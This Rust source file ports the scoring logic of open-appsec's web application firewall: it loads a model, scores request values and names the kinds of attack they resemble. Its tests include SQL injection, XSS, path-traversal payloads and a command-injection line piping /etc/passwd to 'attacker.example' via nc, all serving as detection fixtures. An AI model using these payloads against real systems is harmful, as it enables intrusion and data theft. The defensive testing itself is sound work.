//! The loaded model, and the judgement of a single value: what was found in it,
//! how bad it looks, and which kinds of attack it resembles. Port of the scoring
//! half of WaapScanner.cc (`suspiciousHit`, `getScoreData`, `getScoreFromPool`).
//!
//! What open-appsec learns from a site's own traffic is not here yet: the
//! per-parameter indicator filters and the reputation of the sender. Scores are
//! therefore the model's raw scores.

use crate::indicators::KeywordTypes;
use crate::scan::ScanResult;
use crate::scores::{self, Scores};
use crate::signatures::Signatures;
use std::collections::BTreeSet;

/// Classified values remembered (the original keeps 4096; values repeat across
/// many more senders on a busy site).
const SAMPLE_TYPE_CACHE_ENTRIES: usize = 64 * 1024;

/// Values scoring below this are not reported at all.
pub const SCORE_THRESHOLD: f64 = 1.4f32 as f64;

/// How serious a score is.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum ThreatLevel {
    None,
    Info,
    Low,
    Medium,
    High,
}

impl ThreatLevel {
    pub fn of(score: f64) -> Self {
        if score == 0.0 {
            ThreatLevel::None
        } else if score < 1.0 {
            ThreatLevel::Info
        } else if score < 3.0 {
            ThreatLevel::Low
        } else if score < 6.0 {
            ThreatLevel::Medium
        } else {
            ThreatLevel::High
        }
    }

    pub fn name(self) -> &'static str {
        match self {
            ThreatLevel::None => "none",
            ThreatLevel::Info => "info",
            ThreatLevel::Low => "low",
            ThreatLevel::Medium => "medium",
            ThreatLevel::High => "high",
        }
    }
}

/// A suspicious value.
#[derive(Debug, Clone, PartialEq)]
pub struct Finding {
    /// 1 (nothing) to 10 (certain attack).
    pub score: f64,
    /// The keywords the score was computed from.
    pub keywords: Vec<String>,
    /// Keyword pairs that added to the score.
    pub combinations: Vec<String>,
    /// Names of the pattern groups that matched: the "rules" that fired.
    pub patterns: Vec<String>,
    pub attack_types: BTreeSet<String>,
    pub scan: ScanResult,
}

pub struct Model {
    pub version: String,
    pub signatures: Signatures,
    pub scores: Scores,
    /// Trees that score a value in place of the score table (`waap.trees`).
    pub trees: Option<crate::trees::Trees>,
    /// Which keywords are a normal part of which kind of content
    /// (`waap_kw_type_map`), for the learned type filter.
    pub keyword_types: KeywordTypes,
    /// The score tables as a starting point for what each site learns.
    pub score_pools: std::sync::Arc<crate::score_learning::ScorePools>,
    /// Parts of requests in which nothing at all was found, so they need not be
    /// scanned again.
    pub clean: crate::engine::CleanCache,
    /// The kinds of content values were found to be, by value. The original
    /// keeps the same cache: the classification runs a dozen expressions, for
    /// every value learning looks at.
    sample_types: quick_cache::sync::Cache<u128, std::sync::Arc<std::collections::BTreeSet<String>>>,
    sample_keys: (ahash::RandomState, ahash::RandomState),
}

impl Model {
    /// Reads an open-appsec model file (`waap.data`).
    pub fn load(path: &str) -> Result<Self, String> {
        let text = std::fs::read_to_string(path).map_err(|e| format!("read {path}: {e}"))?;
        let model: serde_json::Value = serde_json::from_str(&text).map_err(|e| format!("{path}: {e}"))?;
        Self::from_json(&model).map_err(|e| format!("{path}: {e}"))
    }

    pub fn from_json(model: &serde_json::Value) -> Result<Self, String> {
        Ok(Self {
            version: model["model_version"].as_str().unwrap_or("unknown").to_string(),
            signatures: Signatures::new(&model["waap_signatures"])?,
            scores: Scores::from_model(model)?,
            trees: None,
            keyword_types: KeywordTypes::from_model(model)?,
            score_pools: std::sync::Arc::new(crate::score_learning::ScorePools::from_model(model)?),
            clean: crate::engine::CleanCache::new(crate::engine::CLEAN_CACHE_ENTRIES),
            sample_types: quick_cache::sync::Cache::new(SAMPLE_TYPE_CACHE_ENTRIES),
            sample_keys: Default::default(),
        })
    }

    /// Judges one value. `location` is where it sits in the request (`url`,
    /// `url_param`, `header`, `cookie`, `body`, ...), `param` its name there.
    /// `None`: nothing worth reporting.
    pub fn judge(&self, value: &[u8], location: &str, param: &str, is_binary: bool, split: Option<&str>) -> Option<Finding> {
        let scan = self.signatures.apply(value, location, is_binary, split)?;
        let finding = self.score(scan, location, param);
        (finding.score >= SCORE_THRESHOLD).then_some(finding)
    }

    /// The kinds of content `sample` could be (`util::get_sample_type`), from
    /// the cache when the same value was classified before.
    pub fn sample_types(&self, sample: &[u8]) -> std::sync::Arc<std::collections::BTreeSet<String>> {
        let key = (u128::from(self.sample_keys.0.hash_one(sample)) << 64) | u128::from(self.sample_keys.1.hash_one(sample));
        if let Some(types) = self.sample_types.get(&key) {
            return types;
        }
        let types = std::sync::Arc::new(crate::util::get_sample_type(&self.signatures, sample));
        self.sample_types.insert(key, types.clone());
        types
    }

    /// Scores what a scan found.
    pub fn score(&self, scan: ScanResult, location: &str, param: &str) -> Finding {
        self.score_with(scan, location, param, |_| {})
    }

    /// Scores what a scan found, after `learned` has had the chance to take out
    /// the keywords that are known to be ordinary in this place.
    pub fn score_with(&self, scan: ScanResult, location: &str, param: &str, learned: impl FnOnce(&mut BTreeSet<String>)) -> Finding {
        self.score_using(&self.scores, scan, location, param, learned)
    }

    /// [`Model::score_with`], reading keyword scores from `scores` (a site's
    /// learned snapshot) instead of the model's own table.
    pub fn score_using(&self, scores: &Scores, mut scan: ScanResult, location: &str, param: &str, learned: impl FnOnce(&mut BTreeSet<String>)) -> Finding {
        // A pattern's name counts as a keyword only when none of the texts it
        // matched is one already: otherwise the same thing would be counted twice.
        let mut set: BTreeSet<String> = scan.keyword_matches.iter().cloned().collect();
        for (group, values) in &scan.found_patterns {
            if !values.iter().any(|value| scan.keyword_matches.contains(value)) {
                set.insert(group.clone());
            }
        }
        learned(&mut set);
        for keyword in self.signatures.filter_parameters.get(param).into_iter().flatten() {
            set.remove(keyword);
        }
        for keyword in &self.signatures.remove_keywords_always {
            set.remove(keyword);
        }

        // from here on the keywords are the ones that count
        scan.keyword_matches = set.iter().cloned().collect();

        // A keyword contained in another one ("passwd" in "/etc/passwd") says
        // nothing more than the longer one does.
        let stripped: Vec<String> = set.iter().map(|k| k.chars().filter(|c| !c.is_ascii_whitespace()).collect()).collect();
        let joined = stripped.join(" ");
        let mut keywords: Vec<String> = Vec::new();
        for keyword in &stripped {
            let occurrences = if keyword.is_empty() { joined.len() + 1 } else { joined.matches(keyword.as_str()).count() };
            let duplicated = stripped.iter().filter(|k| *k == keyword).count() > 1;
            if occurrences < 2 || (duplicated && !keywords.contains(keyword)) {
                keywords.push(keyword.clone());
            }
        }
        keywords.sort();

        let pool = scores::get_score_pool_name_by_location(location);
        let (mut score_array, mut coef_array, mut combinations) = (Vec::new(), Vec::new(), Vec::new());
        if !keywords.is_empty() {
            scores::calc_individual_keywords(scores, pool, &keywords, &mut score_array, &mut coef_array);
            scores::calc_combinations(scores, pool, &keywords, &mut score_array, &mut coef_array, &mut combinations);
        }
        let stats = scores.get_snapshot_stats(pool);
        let score = if stats.is_lin_model {
            scores::calc_logistic_regression_score(&coef_array, stats.lin_model_intercept, stats.lin_model_nnz_coef)
        } else {
            scores::calc_array_score(&score_array)
        };

        let mut attack_types = BTreeSet::new();
        for group in scan.found_patterns.keys() {
            match self.signatures.attack_types.get(group) {
                Some(types) => attack_types.extend(types.iter().cloned()),
                None => drop(attack_types.insert("General".to_string())),
            }
        }
        if attack_types.len() > 1 {
            attack_types.remove("General");
        }

        Finding {
            score,
            keywords,
            combinations,
            patterns: scan.found_patterns.keys().cloned().collect(),
            attack_types,
            scan,
        }
    }
}

#[cfg(test)]
fn read_model(path: &str) -> Option<serde_json::Value> {
    let text = std::fs::read_to_string(path).ok()?;
    Some(serde_json::from_str(&text).expect("model is JSON"))
}

/// A model for the tests, if one is on this machine: `WAAP_MODEL`, else the
/// advanced model, else the basic one, both under `crates/waap/model/`. Model
/// files are not part of the repository.
#[cfg(test)]
pub(crate) fn test_model() -> Option<serde_json::Value> {
    let dir = concat!(env!("CARGO_MANIFEST_DIR"), "/model");
    let found = match std::env::var("WAAP_MODEL") {
        Ok(path) => read_model(&path),
        Err(_) => read_model(&format!("{dir}/advanced/waap.data")).or_else(test_basic_model),
    };
    if found.is_none() {
        eprintln!("skipped: no model file (set WAAP_MODEL, or put waap.data in {dir})");
    }
    found
}

/// open-appsec's basic model, for the tests that check numbers taken from it.
#[cfg(test)]
pub(crate) fn test_basic_model() -> Option<serde_json::Value> {
    read_model(concat!(env!("CARGO_MANIFEST_DIR"), "/model/waap.data"))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn model() -> Option<Model> {
        Some(Model::from_json(&test_model()?).unwrap())
    }

    #[test]
    fn threat_levels() {
        let levels = [0.0, 0.5, 1.0, 2.9, 3.0, 5.9, 6.0, 10.0].map(ThreatLevel::of);
        use ThreatLevel::*;
        assert_eq!(levels, [None, Info, Low, Low, Medium, Medium, High, High]);
    }

    #[test]
    fn ordinary_values_score_nothing() {
        let Some(m) = model() else { return };
        // Well-known headers such as Accept are not among these: the engine checks
        // those against their own formats before any value gets here.
        for (value, location) in [
            ("hello world", "body"),
            ("John O'Brien", "body"),
            ("42", "url_param"),
            ("user@example.com", "body"),
            ("2026-11-23T10:00:00Z", "url_param"),
            ("The quick brown fox jumps over the lazy dog.", "body"),
            ("Blue & green, size 10 (wide)", "body"),
            ("/products/shoes", "url"),
            ("shoes", "url_param"),
        ] {
            let level = m.judge(value.as_bytes(), location, "q", false, None).map_or(ThreatLevel::None, |f| ThreatLevel::of(f.score));
            assert!(level <= ThreatLevel::Low, "{value}: {level:?}");
        }
    }

    #[test]
    fn attacks_score_high() {
        let Some(m) = model() else { return };
        for (value, expected) in [
            ("1' OR '1'='1' -- ", "SQL Injection"),
            ("1 UNION SELECT username, password FROM users", "SQL Injection"),
            ("<script>alert(document.cookie)</script>", "Cross Site Scripting"),
            ("<img src=x onerror=alert(1)>", "Cross Site Scripting"),
            ("../../../../etc/passwd", "Path Traversal"),
            ("; cat /etc/passwd | nc attacker.example 4444", "Remote Code Execution"),
            ("1%27%20OR%20%271%27%3D%271%27%20--%20", "SQL Injection"),
            ("1 UN/**/ION SEL/**/ECT password FR/**/OM users", "SQL Injection"),
            ("..%252f..%252f..%252fetc%252fpasswd", "Path Traversal"),
        ] {
            let found = m.judge(value.as_bytes(), "url_param", "q", false, None);
            let Some(found) = found else { panic!("missed: {value}") };
            eprintln!("{:5.2} {:?} {value}\n      {:?}", found.score, found.attack_types, found.keywords);
            assert!(ThreatLevel::of(found.score) == ThreatLevel::High, "{value}: {}", found.score);
            assert!(found.attack_types.contains(expected), "{value}: {:?}", found.attack_types);
        }
    }

    /// Not a benchmark, only a rough idea of the cost per value. Run with
    /// `cargo test --release -p waf-waap timing -- --nocapture --ignored`.
    #[test]
    #[ignore]
    fn timing() {
        let Some(m) = model() else { return };
        let values: [&[u8]; 4] = [b"shoes", b"The quick brown fox jumps over the lazy dog.", b"1' OR '1'='1' -- ", b"<script>alert(document.cookie)</script>"];
        for value in values {
            let started = std::time::Instant::now();
            for _ in 0..2000 {
                std::hint::black_box(m.judge(std::hint::black_box(value), "url_param", "q", false, None));
            }
            eprintln!("{:8.1} us  {}", started.elapsed().as_secs_f64() * 1e6 / 2000.0, String::from_utf8_lossy(value));
        }
    }
}
